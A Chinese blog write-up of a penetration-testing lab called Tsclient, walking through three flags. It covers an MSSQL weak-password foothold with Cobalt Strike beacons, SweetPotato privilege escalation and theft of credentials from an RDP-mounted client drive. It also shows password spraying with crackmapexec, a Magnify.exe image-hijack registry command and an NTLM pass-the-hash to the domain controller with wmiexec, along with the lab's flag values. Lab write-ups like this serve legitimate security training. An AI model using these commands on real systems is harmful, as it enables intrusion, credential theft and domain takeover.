---
title: "春秋云境——Tsclient"
date: 2025-08-05 18:23:37
category: "内网渗透"
tags: ["春秋云境", "MSSQL", "Cobalt Strike", "镜像劫持", "哈希传递"]
description: "春秋云境 Tsclient 靶场渗透复现：MSSQL 弱口令突破边界、甜土豆提权、RDP 挂载磁盘凭据窃取、密码喷洒、放大镜镜像劫持及 wmiexec 哈希传递接管域控。"
---

# flag01（外网）
fsacn扫描
```bash
sudo ./fscan -h 39.98.120.173 
[sudo] kali 的密码：

   ___                              _    
  / _ \     ___  ___ _ __ __ _  ___| | __ 
 / /_\/____/ __|/ __| '__/ _` |/ __| |/ /
/ /_\\_____\__ \ (__| | | (_| | (__|   <    
\____/     |___/\___|_|  \__,_|\___|_|\_\   
                     fscan version: 1.8.4
start infoscan
39.98.120.173:445 open
39.98.120.173:1433 open
39.98.120.173:80 open
39.98.120.173:139 open
39.98.120.173:135 open
[*] alive ports len is: 5
start vulscan
[*] NetInfo 
[*]39.98.120.173
   [->]WIN-WEB
   [->]172.22.8.18
   [->]2001:0:348b:fb58:1c84:3e55:d89d:8752
[*] WebTitle http://39.98.120.173      code:200 len:703    title:IIS Windows Server
[+] mssql 39.98.120.173:1433:sa 1qaz!QAZ
已完成 5/5                                                                                            
[*] 扫描结束,耗时: 11.935002666s

```
发现`mssql 39.98.120.173:1433:sa 1qaz!QAZ`的mssql漏洞  
使用漏洞利用工具MDUT  
![alt text](/images/image2.png)  
下面直接上线cs  
我们发现权限较低考虑提权  
使用甜土豆提权：  
``` bash
shell C:\Users\Public\SweetPotato.exe -a "whoami"
shell C:\Users\Public\SweetPotato.exe -a C:\Users\Public\2333.exe
```
提权成功，找到flag01
```bash
[08/05 19:44:18] beacon> shell type C:\Users\Administrator\flag\flag01.txt
[08/05 19:44:18] [*] Tasked beacon to run: type C:\Users\Administrator\flag\flag01.txt
[08/05 19:44:18] [+] host called home, sent: 74 bytes
[08/05 19:44:18] [+] received output:
 _________  ________  ________  ___       ___  _______   ________   _________   
|\___   ___\\   ____\|\   ____\|\  \     |\  \|\  ___ \ |\   ___  \|\___   ___\ 
\|___ \  \_\ \  \___|\ \  \___|\ \  \    \ \  \ \   __/|\ \  \\ \  \|___ \  \_| 
     \ \  \ \ \_____  \ \  \    \ \  \    \ \  \ \  \_|/_\ \  \\ \  \   \ \  \  
      \ \  \ \|____|\  \ \  \____\ \  \____\ \  \ \  \_|\ \ \  \\ \  \   \ \  \ 
       \ \__\  ____\_\  \ \_______\ \_______\ \__\ \_______\ \__\\ \__\   \ \__\
        \|__| |\_________\|_______|\|_______|\|__|\|_______|\|__| \|__|    \|__|
              \|_________|                                                      


Getting flag01 is easy, right?

flag01: flag{7e3175da-d833-4d13-82b6-d41021f638f3}
```
# flag02（内网）
先传个fscan  
``` bash
[*] NetInfo 
[*]172.22.8.18
   [->]WIN-WEB
   [->]172.22.8.18
   [->]2001:0:348b:fb58:1c84:3e55:d89d:8752
[*] NetInfo 
[*]172.22.8.31
   [->]WIN19-CLIENT
   [->]172.22.8.31
[*] NetBios 172.22.8.31     XIAORANG\WIN19-CLIENT         
[*] WebTitle http://172.22.8.18        code:200 len:703    title:IIS Windows Server
[*] NetInfo 
[*]172.22.8.46
   [->]WIN2016
   [->]172.22.8.46
[*] NetBios 172.22.8.15     [+] DC:XIAORANG\DC01           
[*] NetInfo 
[*]172.22.8.15
   [->]DC01
   [->]172.22.8.15
[*] NetBios 172.22.8.46     WIN2016.xiaorang.lab                Windows Server 2016 Datacenter 14393
[*] WebTitle http://172.22.8.46        code:200 len:703    title:IIS Windows Server
```
下面内网穿透不过多分析  
cs上 quser查看一下远程桌面会话主机服务器上的用户会话的相关信息  
```bash
[08/05 20:11:02] beacon> shell quser
[08/05 20:11:02] [*] Tasked beacon to run: quser
[08/05 20:11:02] [+] host called home, sent: 36 bytes
[08/05 20:11:02] [+] received output:
 用户名                会话名             ID  状态    空闲时间   登录时间
 john                  rdp-tcp#0           2  运行中       1:07  2025/8/5 19:03
```
发现有john用户，我们让john用户上线cs  
cs上面inject john用户的process就可以了  
`net use`查看挂载情况  
``` bash
[08/05 20:17:11] beacon> shell net use
[08/05 20:17:11] [*] Tasked beacon to run: net use
[08/05 20:17:11] [+] host called home, sent: 38 bytes
[08/05 20:17:11] [+] received output:
会记录新的网络连接。


状态       本地        远程                      网络

-------------------------------------------------------------------------------
                       \\TSCLIENT\C              Microsoft Terminal Services
```
看一下内容  
```bash
[08/05 20:18:24] beacon> shell dir \\TSCLIENT\C
[08/05 20:18:24] [*] Tasked beacon to run: dir \\TSCLIENT\C
[08/05 20:18:24] [+] host called home, sent: 47 bytes
[08/05 20:18:26] [+] received output:
 驱动器 \\TSCLIENT\C 中的卷没有标签。
 卷的序列号是 C2C5-9D0C

 \\TSCLIENT\C 的目录

2022/07/12  10:34                71 credential.txt
2022/05/12  17:04    <DIR>          PerfLogs
2022/07/11  12:53    <DIR>          Program Files
2022/05/18  11:30    <DIR>          Program Files (x86)
2022/07/11  12:47    <DIR>          Users
2022/07/11  12:45    <DIR>          Windows
               1 个文件             71 字节
               5 个目录 30,031,081,472 可用字节

[08/05 20:18:40] beacon> shell type \\TSCLIENT\C\credential.txt
[08/05 20:18:40] [*] Tasked beacon to run: type \\TSCLIENT\C\credential.txt
[08/05 20:18:40] [+] host called home, sent: 63 bytes
[08/05 20:18:40] [+] received output:
xiaorang.lab\Aldrich:Ald@rLMWuy7Z!#

Do you know how to hijack Image?
```
提示我们进行镜像劫持  
回头看看我们fscan的结果  
```bash
172.22.8.31 WIN19-CLIENT
172.22.8.15 DC:XIAORANG\DC01
172.22.8.46 XIAORANG\WIN19-CLIENT
```
尝试登录，用密码喷涂（Aldrich:Ald@rLMWuy7Z!#）  
`crackmapexec smb 172.22.8.0/24 -u 'Aldrich' -p 'Ald@rLMWuy7Z!#'`
```bash
$ crackmapexec smb 172.22.8.0/24 -u 'Aldrich' -p 'Ald@rLMWuy7Z!#' 
SMB         172.22.8.18     445    WIN-WEB          [*] Windows Server 2016 Datacenter 14393 x64 (name:WIN-WEB) (domain:WIN-WEB) (signing:False) (SMBv1:True)
SMB         172.22.8.46     445    WIN2016          [*] Windows Server 2016 Datacenter 14393 x64 (name:WIN2016) (domain:xiaorang.lab) (signing:False) (SMBv1:True)
SMB         172.22.8.31     445    WIN19-CLIENT     [*] Windows 10 / Server 2019 Build 17763 x64 (name:WIN19-CLIENT) (domain:xiaorang.lab) (signing:False) (SMBv1:False)
SMB         172.22.8.15     445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:xiaorang.lab) (signing:True) (SMBv1:False)
SMB         172.22.8.18     445    WIN-WEB          [-] WIN-WEB\Aldrich:Ald@rLMWuy7Z!# STATUS_LOGON_FAILURE 
SMB         172.22.8.46     445    WIN2016          [-] xiaorang.lab\Aldrich:Ald@rLMWuy7Z!# STATUS_PASSWORD_EXPIRED 
SMB         172.22.8.31     445    WIN19-CLIENT     [-] xiaorang.lab\Aldrich:Ald@rLMWuy7Z!# STATUS_PASSWORD_EXPIRED 
SMB         172.22.8.15     445    DC01             [-] xiaorang.lab\Aldrich:Ald@rLMWuy7Z!# STATUS_PASSWORD_EXPIRED 
```
发现密码过期但是可以登录  
登陆一下  
```bash
rdesktop 172.22.8.46 -u 'Aldrich' -p 'Ald@rLMWuy7Z!#' -d 'XIAORANG'
```
根据要求改个密码  
然后做镜像劫持提权  
先配置cs的 代理转发-转发上线  
cmd输入  
```bash
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\Magnify.exe" /v Debugger /t REG_SZ /d "C:\Windows\System32\cmd.exe"    
```
然后锁定用户，打开放大镜后就有了system权限，上线cs即可  
得到第2个flag
```bash
[08/05 22:28:34] beacon> shell type C:\Users\Administrator\flag\flag02.txt
[08/05 22:28:34] [*] Tasked beacon to run: type C:\Users\Administrator\flag\flag02.txt
[08/05 22:28:34] [+] host called home, sent: 74 bytes
[08/05 22:28:34] [+] received output:
   . .    .       . .       . .       .      .       . .       . .       . .    .    
.+'|=|`+.=|`+. .+'|=|`+. .+'|=|`+. .+'|      |`+. .+'|=|`+. .+'|=|`+. .+'|=|`+.=|`+. 
|.+' |  | `+.| |  | `+.| |  | `+.| |  |      |  | |  | `+.| |  | `+ | |.+' |  | `+.| 
     |  |      |  | .    |  |      |  |      |  | |  |=|`.  |  |  | |      |  |      
     |  |      `+.|=|`+. |  |      |  |      |  | |  | `.|  |  |  | |      |  |      
     |  |      .    |  | |  |    . |  |    . |  | |  |    . |  |  | |      |  |      
     |  |      |`+. |  | |  | .+'| |  | .+'| |  | |  | .+'| |  |  | |      |  |      
     |.+'      `+.|=|.+' `+.|=|.+' `+.|=|.+' |.+' `+.|=|.+' `+.|  |.|      |.+'      




flag02: flag{c57f4015-898a-44d2-b519-cc972ddc806e}
```

# flag03（域控）
查看域管理员  
```bash
[08/05 22:35:23] beacon> shell net group "domain admins" /domain
[08/05 22:35:23] [*] Tasked beacon to run: net group "domain admins" /domain
[08/05 22:35:23] [+] host called home, sent: 64 bytes
[08/05 22:35:23] [+] received output:
这项请求将在域 xiaorang.lab 的域控制器处理。

组名     Domain Admins
注释     指定的域管理员

成员

-------------------------------------------------------------------------------
Administrator            WIN2016$
```
抓一下密码  
```bash
[00000003] Primary
	 * Username : WIN2016$
	 * Domain   : XIAORANG
	 * NTLM     : 139991c795e51525d411469752b820f9
	 * SHA1     : ecbb34c42ed79b7345c8599fe8eda28ff7e2ed4a
```
用一下impacket工具箱的脚本  
```bash
python3 wmiexec.py -hashes :139991c795e51525d411469752b820f9 xiaorang.lab/WIN2016\$@172.22.8.15 -codec gbk      # hash登录
```
登陆进去后拿到flag03  
```bash
 _________               __    _                  _    
|  _   _  |             [  |  (_)                / |_  
|_/ | | \_|.--.   .---.  | |  __  .---.  _ .--. `| |-' 
    | |   ( (`\] / /'`\] | | [  |/ /__\\[ `.-. | | |   
   _| |_   `'.'. | \__.  | |  | || \__., | | | | | |,  
  |_____| [\__) )'.___.'[___][___]'.__.'[___||__]\__/  


Congratulations! ! !

flag03: flag{9f77db5b-c706-404c-9e71-a73de17361cc}
```
自此拿到3个flag
